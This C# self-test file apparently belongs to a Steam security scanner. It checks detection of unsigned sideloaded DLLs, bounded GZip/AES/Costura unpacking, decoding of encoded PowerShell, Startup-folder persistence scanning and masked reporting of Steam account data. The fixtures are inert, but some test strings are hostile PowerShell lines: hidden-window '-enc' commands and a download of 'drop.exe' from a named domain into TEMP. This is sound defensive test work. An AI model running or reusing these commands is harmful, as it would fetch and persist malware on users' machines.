using System.Buffers.Binary;
using System.Globalization;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Reflection.Emit;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Security.Cryptography;
using System.Text;
using SteamSentinel.Core.Inspection;
using SteamSentinel.Core.Models;
using SteamSentinel.Core.Remediation;
using SteamSentinel.Core.Reporting;
using SteamSentinel.Core.Scanning;
using SteamSentinel.Core.Steam;
using SteamSentinel.Core.Utilities;

namespace SteamSentinel.SelfTest;

internal static partial class Program
{
    /// <summary>
    /// Phase 1 检测纵深与账号止损验收测试：
    /// 覆盖未知无签名侧载 PE 差集检测、有界静态载荷脱壳还原（GZip/Deflate/Costura/AES-CBC/AES-ECB/PS-enc）、
    /// 开始菜单 Startup 启动目录查杀，以及只读 Steam 账号暴露面评估模型。
    /// </summary>
    internal static async Task TestV050Phase1DetectAsync(string root, RuleSet rules)
    {
        string workDir = Path.Combine(root, "v050-phase1-detect-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(workDir);

        await TestUnlistedUnsignedBinaryDiffAsync(workDir, rules);
        TestBoundedPayloadUnpackerAndManagedPacking();
        await TestStartupFolderScanningAsync(workDir, rules);
        await TestSteamAccountExposureAssessorAsync(workDir);
    }

    private static async Task TestUnlistedUnsignedBinaryDiffAsync(string workDir, RuleSet baseRules)
    {
        string steamRoot = Path.Combine(workDir, "steam-diff");
        string pkgDir = Path.Combine(steamRoot, "package");
        string binDir = Path.Combine(steamRoot, "bin");
        string win64Dir = Path.Combine(steamRoot, "win64");
        string cefSubDir = Path.Combine(steamRoot, "bin", "cef", "cef.win7x64");
        string millenniumDir = Path.Combine(steamRoot, "millennium");
        Directory.CreateDirectory(pkgDir);
        Directory.CreateDirectory(binDir);
        Directory.CreateDirectory(win64Dir);
        Directory.CreateDirectory(cefSubDir);
        Directory.CreateDirectory(millenniumDir);

        byte[] officialSteamExe = "MZ_OFFICIAL_STEAM_EXE_V050"u8.ToArray();
        byte[] officialUnsignedDll = "MZ_OFFICIAL_MSS32_UNSIGNED_V050"u8.ToArray();
        byte[] signedThirdPartyDll = "MZ_SIGNED_THIRDPARTY_AUDIO_V050"u8.ToArray();
        byte[] signedMsDll = "MZ_SIGNED_MICROSOFT_RUNTIME_V050"u8.ToArray();
        byte[] signedValveDll = "MZ_SIGNED_VALVE_HELPER_V050"u8.ToArray();
        byte[] rogueDll = "MZ_ROGUE_UNLISTED_SIDELOAD_DLL"u8.ToArray();
        byte[] rogueAsi = "MZ_ROGUE_UNLISTED_CEF_ASI"u8.ToArray();
        byte[] rogueDrv = "MZ_ROGUE_UNLISTED_ROOT_DRV"u8.ToArray();
        byte[] rogueExe = "MZ_ROGUE_UNLISTED_ROOT_EXE"u8.ToArray();
        byte[] knownMalwareDll = ("MZ_KNOWN_MALWARE_DLL_" + Guid.NewGuid().ToString("N")).Select(c => (byte)c).ToArray();
        byte[] millenniumWsock = "MZ_MILLENNIUM_WSOCK32_SHIM"u8.ToArray();
        byte[] millenniumPlugin = "MZ_MILLENNIUM_INTERNAL_PLUGIN"u8.ToArray();

        // 构造通过 GZip 包装内嵌核心载荷的未知未签名 DLL
        byte[] core = EmbeddedCoreFixture();
        string coreHash = Hashing.Sha256Bytes(core);
        byte[] embeddedHostDll = BuildGzipEmbeddedHostAssembly(core);

        string steamExePath = Path.Combine(steamRoot, "steam.exe");
        string officialUnsignedPath = Path.Combine(binDir, "mss32.dll");
        string signedThirdPartyPath = Path.Combine(binDir, "thirdparty_overlay.dll");
        string signedMsPath = Path.Combine(win64Dir, "vcruntime_signed.dll");
        string signedValvePath = Path.Combine(win64Dir, "vstdlib_signed.dll");
        string rogueDllPath = Path.Combine(binDir, "unknown_unsigned.dll");
        string rogueAsiPath = Path.Combine(cefSubDir, "inject_helper.asi");
        string rogueDrvPath = Path.Combine(steamRoot, "stealth_filter.drv");
        string rogueExePath = Path.Combine(steamRoot, "rogue_launcher.exe");
        string knownMalwarePath = Path.Combine(binDir, "stealer_drop.dll");
        string embeddedCorePath = Path.Combine(win64Dir, "embedded_core_drop.dll");
        string wsockPath = Path.Combine(steamRoot, "wsock32.dll");
        string millenniumPluginPath = Path.Combine(millenniumDir, "millennium.dll");

        await File.WriteAllBytesAsync(steamExePath, officialSteamExe);
        await File.WriteAllBytesAsync(officialUnsignedPath, officialUnsignedDll);
        await File.WriteAllBytesAsync(signedThirdPartyPath, signedThirdPartyDll);
        await File.WriteAllBytesAsync(signedMsPath, signedMsDll);
        await File.WriteAllBytesAsync(signedValvePath, signedValveDll);
        await File.WriteAllBytesAsync(rogueDllPath, rogueDll);
        await File.WriteAllBytesAsync(rogueAsiPath, rogueAsi);
        await File.WriteAllBytesAsync(rogueDrvPath, rogueDrv);
        await File.WriteAllBytesAsync(rogueExePath, rogueExe);
        await File.WriteAllBytesAsync(knownMalwarePath, knownMalwareDll);
        await File.WriteAllBytesAsync(embeddedCorePath, embeddedHostDll);
        await File.WriteAllBytesAsync(wsockPath, millenniumWsock);
        await File.WriteAllBytesAsync(millenniumPluginPath, millenniumPlugin);

        byte[] dummyZip = CreateZipBytes(("steam.exe", officialSteamExe));
        byte[] dummyVz = CreateVzBytes(dummyZip);
        string dummyZipSha = Hashing.Sha256Bytes(dummyZip);
        string dummyVzSha = Hashing.Sha256Bytes(dummyVz);
        await File.WriteAllBytesAsync(Path.Combine(pkgDir, "steam_win64.zip.1111"), dummyZip);
        await File.WriteAllBytesAsync(Path.Combine(pkgDir, "steam_win64.zip.vz.2222_123"), dummyVz);

        string manifest = """
            "steam_client_win64"
            {
                "manifest_version"        "1"
                "steam_win64"
                {
                    "file"        "steam_win64.zip.1111"
                    "size"        "{{SIZE}}"
                    "sha2"        "{{SHA}}"
                    "zipvz"       "steam_win64.zip.vz.2222_123"
                    "sha2vz"      "{{VZSHA}}"
                    "IsBootstrapperPackage"        "1"
                }
            }
            """.Replace("{{SIZE}}", dummyZip.Length.ToString(CultureInfo.InvariantCulture))
               .Replace("{{SHA}}", dummyZipSha)
               .Replace("{{VZSHA}}", dummyVzSha);
        await File.WriteAllTextAsync(Path.Combine(pkgDir, "steam_client_win64.manifest"), manifest, new UTF8Encoding(false));

        // 为 steam.exe 与官方无签名 bin\mss32.dll 生成带有效 SHA1 的 .installed 清单
        string installedBodyLf =
            $"bin\\,-1;1794535550;0\n" +
            $"steam.exe,{officialSteamExe.Length};1794535550;{SteamPackageArchive.ComputeCrc32(officialSteamExe)}\n" +
            $"bin\\mss32.dll,{officialUnsignedDll.Length};1794535550;{SteamPackageArchive.ComputeCrc32(officialUnsignedDll)}\n" +
            $"OSVER=20\nVERSION=3\n";
        string installedSha1 = Convert.ToHexString(SHA1.HashData(Encoding.UTF8.GetBytes(installedBodyLf)));
        string installedFullCrlf = (installedBodyLf + $"SHA1={installedSha1}\n").Replace("\n", "\r\n", StringComparison.Ordinal);
        await File.WriteAllTextAsync(Path.Combine(pkgDir, "steam_client_win64.installed"), installedFullCrlf, new UTF8Encoding(false));

        string knownMalwareHash = Hashing.Sha256Bytes(knownMalwareDll);
        RuleSet testRules = new()
        {
            SteamInjectionNames = baseRules.SteamInjectionNames,
            KnownHashes =
            [
                new HashRule { Id = "TEST-KNOWN-STEALER", Label = "TestFamily", Sha256 = knownMalwareHash, Malware = true, Severity = FindingSeverity.Critical },
                new HashRule { Id = "STEAMALERT-CORE", Label = "SteamAlert", Sha256 = coreHash, Malware = true, Severity = FindingSeverity.Critical }
            ]
        };

        SignatureResult MockVerify(string filePath, Microsoft.Win32.SafeHandles.SafeFileHandle? _)
        {
            if (filePath.Equals(steamExePath, StringComparison.OrdinalIgnoreCase) ||
                filePath.Equals(signedValvePath, StringComparison.OrdinalIgnoreCase))
            {
                return new SignatureResult(SignatureStatus.Valid, "Trusted Valve")
                { SignerSubject = "CN=Valve, O=Valve, C=US", IsValveSigner = true };
            }
            if (filePath.Equals(signedMsPath, StringComparison.OrdinalIgnoreCase))
            {
                return new SignatureResult(SignatureStatus.Valid, "Trusted Microsoft")
                { SignerSubject = "CN=Microsoft Corporation, O=Microsoft Corporation, C=US" };
            }
            if (filePath.Equals(signedThirdPartyPath, StringComparison.OrdinalIgnoreCase))
            {
                return new SignatureResult(SignatureStatus.Valid, "Trusted ThirdParty")
                { SignerSubject = "CN=ThirdParty Audio Inc., O=ThirdParty Audio Inc." };
            }
            return new SignatureResult(SignatureStatus.Unsigned, "Unsigned test binary");
        }

        SteamSecurityScanner scanner = new(testRules, MockVerify);
        SteamLayout layout = new();
        layout.SteamRoots.Add(steamRoot);
        ScanReport report = new();
        await scanner.ScanAsync(layout, report, CancellationToken.None);

        Finding[] unlistedFindings = report.Findings
            .Where(f => f.RuleId == "STEAM-UNLISTED-UNSIGNED-BINARY")
            .ToArray();

        Check("差集检测: 清单外未签名 .dll/.asi/.drv/.exe 均应检出 STEAM-UNLISTED-UNSIGNED-BINARY (High/82)",
            unlistedFindings.Any(f => f.Target.Equals(rogueDllPath, StringComparison.OrdinalIgnoreCase) &&
                                      f.Category == FindingCategory.Steam && f.Severity == FindingSeverity.High && f.Score == 82 && !f.CanRemediate) &&
            unlistedFindings.Any(f => f.Target.Equals(rogueAsiPath, StringComparison.OrdinalIgnoreCase) &&
                                      f.Severity == FindingSeverity.High && f.Score == 82) &&
            unlistedFindings.Any(f => f.Target.Equals(rogueDrvPath, StringComparison.OrdinalIgnoreCase) &&
                                      f.Severity == FindingSeverity.High && f.Score == 82) &&
            unlistedFindings.Any(f => f.Target.Equals(rogueExePath, StringComparison.OrdinalIgnoreCase) &&
                                      f.Severity == FindingSeverity.High && f.Score == 82));

        Check("差集检测: 官方 .installed 匹配项与有效 Valve/Microsoft/第三方签名二进制均必须放行",
            !unlistedFindings.Any(f => f.Target.Equals(officialUnsignedPath, StringComparison.OrdinalIgnoreCase)) &&
            !unlistedFindings.Any(f => f.Target.Equals(signedThirdPartyPath, StringComparison.OrdinalIgnoreCase)) &&
            !unlistedFindings.Any(f => f.Target.Equals(signedMsPath, StringComparison.OrdinalIgnoreCase)) &&
            !unlistedFindings.Any(f => f.Target.Equals(signedValvePath, StringComparison.OrdinalIgnoreCase)) &&
            !unlistedFindings.Any(f => f.Target.Equals(steamExePath, StringComparison.OrdinalIgnoreCase)));

        Check("差集检测: millennium 及其 candidateDll (wsock32.dll) 不产生重复差集误报",
            !unlistedFindings.Any(f => f.Target.Equals(wsockPath, StringComparison.OrdinalIgnoreCase)) &&
            !unlistedFindings.Any(f => f.Target.Equals(millenniumPluginPath, StringComparison.OrdinalIgnoreCase)) &&
            report.Findings.Any(f => f.RuleId == "STEAM-PROXY-DLL-PRESENT" &&
                                     f.Target.Equals(wsockPath, StringComparison.OrdinalIgnoreCase) &&
                                     f.Severity == FindingSeverity.Medium));

        Finding? malwareFinding = unlistedFindings.FirstOrDefault(f => f.Target.Equals(knownMalwarePath, StringComparison.OrdinalIgnoreCase));
        Finding? embeddedFinding = unlistedFindings.FirstOrDefault(f => f.Target.Equals(embeddedCorePath, StringComparison.OrdinalIgnoreCase));
        Check("差集检测: 命中已知恶意哈希升级 Critical 并支持 QuarantineFile",
            malwareFinding is { Severity: FindingSeverity.Critical, Score: 100, CanRemediate: true, IsKnownMalware: true } &&
            malwareFinding.TargetSha256 == knownMalwareHash &&
            malwareFinding.SuggestedActions.SequenceEqual([SuggestedActionKind.QuarantineFile]));

        Check("差集检测: 经 SteamAlertEmbeddedEvidence 证明的内嵌核心 DLL 升级 Critical 并支持 QuarantineFile",
            embeddedFinding is { Severity: FindingSeverity.Critical, Score: 100, CanRemediate: true, ReasonCode: SteamAlertEmbeddedEvidence.ReasonCode } &&
            embeddedFinding.TargetSha256 == Hashing.Sha256Bytes(embeddedHostDll) &&
            embeddedFinding.SuggestedActions.SequenceEqual([SuggestedActionKind.QuarantineFile]));
    }

    private static void TestBoundedPayloadUnpackerAndManagedPacking()
    {
        byte[] samplePe = BuildMinimalMzFixture("INERT_MZ_INNER_PAYLOAD_" + new string('X', 64));

        // 1. GZip / Deflate / Costura 静态解压与 16 MiB 上限验证
        byte[] gzipped = CompressGZip(samplePe);
        byte[] deflated = CompressDeflate(samplePe);
        Check("载荷还原器: GZip / Deflate / Costura.Fody 有界内存解压成功",
            BoundedPayloadUnpacker.IsGZip(gzipped) &&
            BoundedPayloadUnpacker.IsCosturaResourceName("costura.evil.core.dll.compressed") &&
            !BoundedPayloadUnpacker.IsCosturaResourceName("normal.resources") &&
            BoundedPayloadUnpacker.TryDecompressGZip(gzipped, out byte[]? gzOut) && gzOut!.SequenceEqual(samplePe) &&
            BoundedPayloadUnpacker.TryDecompressDeflate(deflated, out byte[]? dfOut) && dfOut!.SequenceEqual(samplePe) &&
            BoundedPayloadUnpacker.TryDecompressCostura("costura.evil.core.dll.compressed", deflated, out byte[]? cosOut) && cosOut!.SequenceEqual(samplePe));

        // 验证 16 MiB 有界解压硬上限拦截 GZip 炸弹
        byte[] oversizedZero = new byte[BoundedPayloadUnpacker.MaximumOutputBytes + 4096];
        byte[] bombGzip = CompressGZip(oversizedZero);
        byte[] invalidHeaderGzip = [0x1F, 0x8B, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xFF];
        Check("载荷还原器: 超过 16 MiB 解压上限必须拒绝防炸弹溢出",
            !BoundedPayloadUnpacker.TryDecompressGZip(bombGzip, out _, BoundedPayloadUnpacker.MaximumOutputBytes) &&
            !BoundedPayloadUnpacker.TryDecompressGZip(invalidHeaderGzip, out _));

        // 2. AES-CBC 与 AES-ECB PKCS7 静态解密测试
        byte[] aesKey256 = SHA256.HashData("v050-aes256-key"u8);
        byte[] aesKey128 = MD5.HashData("v050-aes128-key"u8);
        byte[] aesIv = MD5.HashData("v050-aes-iv"u8);
        byte[] cbcCipher = EncryptAes(samplePe, aesKey256, aesIv, CipherMode.CBC);
        byte[] ecbCipher = EncryptAes(samplePe, aesKey128, null, CipherMode.ECB);
        byte[] wrongKey = new byte[32];
        Check("载荷还原器: AES-CBC / AES-ECB PKCS7 静默解密及错误密钥拒绝",
            BoundedPayloadUnpacker.TryDecryptAes(cbcCipher, aesKey256, aesIv, CipherMode.CBC, out byte[]? cbcOut, PaddingMode.PKCS7) &&
            cbcOut!.SequenceEqual(samplePe) &&
            BoundedPayloadUnpacker.TryDecryptAes(ecbCipher, aesKey128, [], CipherMode.ECB, out byte[]? ecbOut, PaddingMode.PKCS7) &&
            ecbOut!.SequenceEqual(samplePe) &&
            (!BoundedPayloadUnpacker.TryDecryptAes(cbcCipher, wrongKey, aesIv, CipherMode.CBC, out byte[]? badOut, PaddingMode.PKCS7) ||
             !badOut!.SequenceEqual(samplePe)));

        // 3. 最大嵌套深度 3 验证（深度 3 成功还原 PE，深度 4 受上限拦截）
        byte[] depth3 = CompressGZip(CompressGZip(CompressGZip(samplePe)));
        byte[] depth4 = CompressGZip(depth3);
        IReadOnlyList<UnpackedPayload> unpacked3 = BoundedPayloadUnpacker.UnpackCandidatePePayloads(depth3, "nested3");
        IReadOnlyList<UnpackedPayload> unpacked4 = BoundedPayloadUnpacker.UnpackCandidatePePayloads(depth4, "nested4");
        Check("载荷还原器: 递归解包允许嵌套深度 3 并严守深度 3 硬上限",
            unpacked3.Any(p => p.Bytes.SequenceEqual(samplePe)) &&
            !unpacked4.Any(p => p.Bytes.SequenceEqual(samplePe)));

        // 4. PowerShell -enc / -EncodedCommand 与 FromBase64String 静态解码展开
        string hiddenInner = "powershell -Command \"$u='https://luminovastella.top/api'; $m='Global\\\\SteamAlertMutex'; Invoke-WebRequest $u\"";
        string b64Inner = Convert.ToBase64String(Encoding.UTF8.GetBytes(hiddenInner));
        string wrapperPs = $"[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{b64Inner}'))";
        string utf16Enc = Convert.ToBase64String(Encoding.Unicode.GetBytes(wrapperPs));
        string cliLine = $"powershell.exe -NoProfile -WindowStyle Hidden -enc {utf16Enc}";
        ScriptExpansionResult scriptResult = BoundedPayloadUnpacker.ExpandEncodedScriptText(cliLine);
        Check("载荷还原器: PowerShell -enc UTF-16LE 与嵌套 FromBase64String 静态展开可见域/互斥体",
            scriptResult.DecodedSegments.Count >= 2 &&
            scriptResult.ExpandedText.Contains("luminovastella.top", StringComparison.OrdinalIgnoreCase) &&
            scriptResult.ExpandedText.Contains("SteamAlertMutex", StringComparison.Ordinal));

        // 5. .NET 托管资源脱壳与 .cctor AES-CBC / Costura 静态还原接入验证
        byte[] core = EmbeddedCoreFixture();
        string coreHash = Hashing.Sha256Bytes(core);
        RuleSet rules = new()
        {
            KnownHashes = [new HashRule { Id = "STEAMALERT-CORE", Sha256 = coreHash, Malware = true, Severity = FindingSeverity.Critical }]
        };

        byte[] gzHost = BuildGzipEmbeddedHostAssembly(core);
        byte[] costuraHost = BuildCosturaEmbeddedHostAssembly(core);
        byte[] aesCbcHost = BuildAesCtorHostAssembly(core, aesKey256, aesIv, CipherMode.CBC);
        byte[] aesEcbHost = BuildAesCtorHostAssembly(core, aesKey128, [], CipherMode.ECB);
        byte[] aesWrongKeyHost = BuildAesCtorHostAssembly(core, aesKey256, aesIv, CipherMode.CBC, cctorKeyOverride: wrongKey);

        SteamAlertEmbeddedProof? InspectEmbedded(byte[] peBytes)
        {
            using MemoryStream ms = new(peBytes);
            return SteamAlertEmbeddedEvidence.Inspect(ms, rules);
        }

        Check("托管脱壳检测: GZip 流 / Costura.Fody 宿主精准还原内嵌核心",
            InspectEmbedded(gzHost)?.PayloadSha256 == coreHash &&
            InspectEmbedded(costuraHost)?.PayloadSha256 == coreHash);
        Check("托管脱壳检测: .cctor AES-CBC / AES-ECB PKCS7 宿主精准还原内嵌核心且拒绝错密钥",
            InspectEmbedded(aesCbcHost)?.PayloadSha256 == coreHash &&
            InspectEmbedded(aesEcbHost)?.PayloadSha256 == coreHash &&
            InspectEmbedded(aesWrongKeyHost) is null);

        // 验证 ManagedSteamAlertInspector 也能透视 Costura / GZip / AES-CBC 外壳检测内层 ResidentHost
        byte[] innerSteamDebugCore = InnerFixture(true, true);
        byte[] gzResident = BuildGzipEmbeddedHostAssembly(innerSteamDebugCore);
        byte[] aesResident = BuildAesCtorHostAssembly(innerSteamDebugCore, aesKey256, aesIv, CipherMode.CBC);
        ManagedSteamAlertMatch InspectManaged(byte[] peBytes)
        {
            using MemoryStream ms = new(peBytes);
            return ManagedSteamAlertInspector.Inspect(ms, CancellationToken.None);
        }
        Check("托管脱壳检测: ManagedSteamAlertInspector 透视 GZip 与 AES-CBC 壳识出内层 ResidentHost",
            InspectManaged(gzResident) == ManagedSteamAlertMatch.ResidentHost &&
            InspectManaged(aesResident) == ManagedSteamAlertMatch.ResidentHost);
    }

    private static async Task TestStartupFolderScanningAsync(string workDir, RuleSet baseRules)
    {
        string startupDir = Path.Combine(workDir, "startup-fixture");
        string payloadDir = Path.Combine(workDir, "payloads");
        Directory.CreateDirectory(startupDir);
        Directory.CreateDirectory(payloadDir);

        // 1. 直接放在启动目录中的已知恶意 .bat 与内嵌核心 .exe
        byte[] badBatBytes = "@echo off\nrem STEAMALERT_STARTUP_KNOWN_BAT\n"u8.ToArray();
        string badBatPath = Path.Combine(startupDir, "steam_sync.bat");
        await File.WriteAllBytesAsync(badBatPath, badBatBytes);
        string badBatHash = Hashing.Sha256Bytes(badBatBytes);

        byte[] core = EmbeddedCoreFixture();
        string coreHash = Hashing.Sha256Bytes(core);
        byte[] aesKey = SHA256.HashData("startup-aes-key"u8);
        byte[] aesIv = MD5.HashData("startup-aes-iv"u8);
        byte[] packedStartupExe = BuildAesCtorHostAssembly(core, aesKey, aesIv, CipherMode.CBC);
        string packedExePath = Path.Combine(payloadDir, "resident_worker.exe");
        await File.WriteAllBytesAsync(packedExePath, packedStartupExe);
        string packedExeHash = Hashing.Sha256Bytes(packedStartupExe);

        // 2. 启动目录中的 .lnk 指向内嵌核心 .exe（验证 QuarantineFile 目标落到 PE 本体）
        string maliciousLnkPath = Path.Combine(startupDir, "HelperLauncher.lnk");
        await File.WriteAllBytesAsync(maliciousLnkPath, BuildShellLinkBytes(packedExePath, "--silent", payloadDir));

        // 3. 携带 Base64/-enc 隐藏域名的 .ps1 与直接运行 -enc 的 .lnk
        string decodedPsScript = "Invoke-WebRequest -Uri 'https://luminovastella.top/drop.exe' -OutFile \"$env:TEMP\\x.exe\"";
        string b64Ps = Convert.ToBase64String(Encoding.UTF8.GetBytes(decodedPsScript));
        string encodedPsPath = Path.Combine(startupDir, "update_check.ps1");
        await File.WriteAllTextAsync(encodedPsPath,
            $"$p = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('{b64Ps}'))\r\nWrite-Output $p\r\n",
            new UTF8Encoding(false));

        string encodedLinkArgs = "-NoProfile -WindowStyle Hidden -enc " + Convert.ToBase64String(Encoding.Unicode.GetBytes("Start-Sleep 1; Invoke-WebRequest https://luminovastella.top/ping"));
        string encodedLnkPath = Path.Combine(startupDir, "CloudUpdater.lnk");
        string safeCmdHost = Environment.SystemDirectory + "\\WindowsPowerShell\\v1.0\\powershell.exe";
        await File.WriteAllBytesAsync(encodedLnkPath, BuildShellLinkBytes(safeCmdHost, encodedLinkArgs, Environment.SystemDirectory));

        // 4. 良性夹具：desktop.ini + 指向记事本的普通 .lnk（必须零误报）
        await File.WriteAllTextAsync(Path.Combine(startupDir, "desktop.ini"), "[.ShellClassInfo]\r\n", new UTF8Encoding(false));
        await File.WriteAllBytesAsync(Path.Combine(startupDir, "Notes.lnk"),
            BuildShellLinkBytes(Path.Combine(Environment.SystemDirectory, "notepad.exe"), string.Empty, Environment.SystemDirectory));

        RuleSet testRules = new()
        {
            KnownDomains = baseRules.KnownDomains.Count > 0 ? baseRules.KnownDomains : ["luminovastella.top"],
            SuspiciousStrings = baseRules.SuspiciousStrings,
            KnownHashes =
            [
                new HashRule { Id = "TEST-STARTUP-BAT", Label = "StartupBat", Sha256 = badBatHash, Malware = true, Severity = FindingSeverity.Critical },
                new HashRule { Id = "STEAMALERT-CORE", Label = "SteamAlert", Sha256 = coreHash, Malware = true, Severity = FindingSeverity.Critical }
            ]
        };

        SystemScanner scanner = new(testRules);
        ScanReport report = new();
        await scanner.ScanStartupFoldersAsync(report, [startupDir], CancellationToken.None);

        Finding? batFinding = report.Findings.FirstOrDefault(f => f.Target.Equals(badBatPath, StringComparison.OrdinalIgnoreCase));
        Finding? exeFinding = report.Findings.FirstOrDefault(f => f.Target.Equals(packedExePath, StringComparison.OrdinalIgnoreCase));
        Finding? exeLinkFinding = report.Findings.FirstOrDefault(f => f.Target.Equals(maliciousLnkPath, StringComparison.OrdinalIgnoreCase));
        Finding? psFinding = report.Findings.FirstOrDefault(f => f.Target.Equals(encodedPsPath, StringComparison.OrdinalIgnoreCase));
        Finding? encLinkFinding = report.Findings.FirstOrDefault(f => f.Target.Equals(encodedLnkPath, StringComparison.OrdinalIgnoreCase));

        Check("启动目录查杀: 已知恶意 .bat 精确绑定哈希并生成 File/QuarantineFile 发现项",
            batFinding is { Category: FindingCategory.File, Severity: FindingSeverity.Critical, CanRemediate: true } &&
            batFinding.Sha256 == badBatHash &&
            batFinding.TargetSha256 == badBatHash &&
            batFinding.SuggestedActions.SequenceEqual([SuggestedActionKind.QuarantineFile]));

        Check("启动目录查杀: .lnk 指向内嵌核心 PE 时绑定 PE 精确哈希生成 File/QuarantineFile 与快捷方式持久化发现项",
            exeFinding is { RuleId: SteamAlertEmbeddedEvidence.RuleId, Category: FindingCategory.File, Severity: FindingSeverity.Critical, CanRemediate: true } &&
            exeFinding.TargetSha256 == packedExeHash &&
            exeFinding.SuggestedActions.SequenceEqual([SuggestedActionKind.QuarantineFile]) &&
            exeLinkFinding is { RuleId: "PERSISTENCE-STARTUP-LINK", Category: FindingCategory.Persistence, Severity: FindingSeverity.Critical } &&
            exeLinkFinding.RelatedFileSha256 == packedExeHash);

        Check("启动目录查杀: FromBase64String .ps1 与 -enc 快捷方式经静态解码展开后精准检出",
            psFinding is { RuleId: "STARTUP-SUSPICIOUS-SCRIPT", Severity: FindingSeverity.High, CanRemediate: false } &&
            encLinkFinding is { RuleId: "PERSISTENCE-STARTUP-LINK", Severity: FindingSeverity.High, CanRemediate: false });

        Check("启动目录查杀: 良性 desktop.ini 与正常记事本 .lnk 零误报",
            !report.Findings.Any(f => f.Target.EndsWith("desktop.ini", StringComparison.OrdinalIgnoreCase) ||
                                      f.Target.EndsWith("Notes.lnk", StringComparison.OrdinalIgnoreCase)));
    }

    private static async Task TestSteamAccountExposureAssessorAsync(string workDir)
    {
        string steamRoot = Path.Combine(workDir, "steam-account-fixture");
        string configDir = Path.Combine(steamRoot, "config");
        Directory.CreateDirectory(configDir);
        string vdfPath = Path.Combine(configDir, "loginusers.vdf");

        string vdfContent = """
            "users"
            {
                "76561198012345678"
                {
                    "AccountName"        "aliceplayer"
                    "PersonaName"        "SecretPersonaDoNotExpose"
                    "RememberPassword"   "1"
                    "MostRecent"         "1"
                    "Timestamp"          "1735000000"
                    "RefreshToken"       "SUPER_SECRET_TOKEN_XYZ"
                }
                "76561198099881234"
                {
                    "AccountName"        "bo"
                    "PersonaName"        "SecondPersona"
                    "MostRecent"         "0"
                    "Timestamp"          "1700000000"
                }
            }
            """;
        await File.WriteAllTextAsync(vdfPath, vdfContent, new UTF8Encoding(false));

        // 测试超限 > 1 MiB 文件必须安全拒绝并返回空列表
        string oversizedVdfPath = Path.Combine(workDir, "oversized_loginusers.vdf");
        await File.WriteAllBytesAsync(oversizedVdfPath, new byte[SteamAccountExposureAssessor.MaximumLoginUsersBytes + 64]);
        Check("账号暴露评估: 超过 1 MiB 上限的 loginusers.vdf 必须安全拒绝",
            SteamAccountExposureAssessor.ParseLoginUsersFile(oversizedVdfPath).Count == 0);

        SteamLayout fixtureLayout = new();
        fixtureLayout.SteamRoots.Add(steamRoot);
        ScanReport cleanReport = new();
        SteamAccountExposureAssessment noneAssessment = SteamAccountExposureAssessor.Assess(cleanReport, fixtureLayout);

        string serializedClean = System.Text.Json.JsonSerializer.Serialize(noneAssessment);
        Check("账号暴露评估: 多账号脱敏解析仅留首尾掩码与 SteamID 末 4 位且绝不泄漏敏感原文",
            noneAssessment.Accounts.Count == 2 &&
            noneAssessment.Accounts[0] is { AccountMask: "a***r", SteamIdSuffix: "5678", MostRecent: true } &&
            noneAssessment.Accounts[0].LastLoginUtc == DateTimeOffset.FromUnixTimeSeconds(1735000000) &&
            noneAssessment.Accounts[1] is { AccountMask: "b*", SteamIdSuffix: "1234", MostRecent: false } &&
            !serializedClean.Contains("aliceplayer", StringComparison.OrdinalIgnoreCase) &&
            !serializedClean.Contains("76561198012345678", StringComparison.Ordinal) &&
            !serializedClean.Contains("SecretPersona", StringComparison.OrdinalIgnoreCase) &&
            !serializedClean.Contains("SUPER_SECRET_TOKEN", StringComparison.Ordinal));

        ScanReport lowReport = new()
        {
            Findings = [new Finding { RuleId = "STEAM-PROXY-DLL-PRESENT", Category = FindingCategory.Steam, Severity = FindingSeverity.Medium, Score = 45, Target = "wsock32.dll" }]
        };
        ScanReport elevatedReport = new()
        {
            Findings = [new Finding { RuleId = "STARTUP-SUSPICIOUS-SCRIPT", Category = FindingCategory.File, Severity = FindingSeverity.High, Score = 82, Target = "x.ps1" }]
        };
        ScanReport criticalReport = new()
        {
            Findings = [new Finding { RuleId = "STEAMALERT-UI-INJECTION", Category = FindingCategory.Steam, Severity = FindingSeverity.Critical, Score = 100, Target = "steamui" }]
        };

        SteamAccountExposureAssessment lowAssessment = SteamAccountExposureAssessor.Assess(lowReport, fixtureLayout);
        SteamAccountExposureAssessment elevatedAssessment = SteamAccountExposureAssessor.Assess(elevatedReport, fixtureLayout);
        SteamAccountExposureAssessment criticalAssessment = SteamAccountExposureAssessor.Assess(criticalReport, fixtureLayout);

        Check("账号暴露评估: 四级风险映射 None / Low / Elevated / Critical 与四步止损清单均正确",
            noneAssessment.ExposureLevel == SteamAccountExposureLevel.None &&
            lowAssessment.ExposureLevel == SteamAccountExposureLevel.Low &&
            elevatedAssessment.ExposureLevel == SteamAccountExposureLevel.Elevated &&
            criticalAssessment.ExposureLevel == SteamAccountExposureLevel.Critical &&
            criticalAssessment.Checklist.Count == 4 &&
            criticalAssessment.Checklist.Select(s => s.StepKey).SequenceEqual(["RevokeApiKey", "DeauthorizeDevices", "InspectTradesAndMarket", "RotatePasswordAndRecoveryCode"]));

        using (DisplayText.UseCulture(DisplayText.Chinese))
        {
            string zhSummary = criticalAssessment.SummaryText.Display;
            string zhStep1 = criticalAssessment.Checklist[0].TitleText.Display;
            using (DisplayText.UseCulture(DisplayText.English))
            {
                string enSummary = criticalAssessment.SummaryText.Display;
                string enStep1 = criticalAssessment.Checklist[0].TitleText.Display;
                Check("账号暴露评估: 双语原因与四步清单在 zh-Hans 与 en-US 下均正确渲染",
                    !string.IsNullOrWhiteSpace(zhSummary) && zhSummary.Contains("止损", StringComparison.Ordinal) &&
                    zhStep1.Contains("API Key", StringComparison.Ordinal) &&
                    !string.IsNullOrWhiteSpace(enSummary) && enSummary.Contains("Critical", StringComparison.Ordinal) &&
                    enStep1.Contains("API keys", StringComparison.OrdinalIgnoreCase));
            }
        }
    }

    private static byte[] BuildMinimalMzFixture(string marker)
    {
        byte[] tail = Encoding.UTF8.GetBytes(marker);
        byte[] pe = new byte[Math.Max(144, 0x48 + tail.Length)];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        BinaryPrimitives.WriteInt32LittleEndian(pe.AsSpan(0x3C, 4), 0x40);
        pe[0x40] = (byte)'P';
        pe[0x41] = (byte)'E';
        pe[0x42] = 0;
        pe[0x43] = 0;
        tail.CopyTo(pe, 0x48);
        return pe;
    }

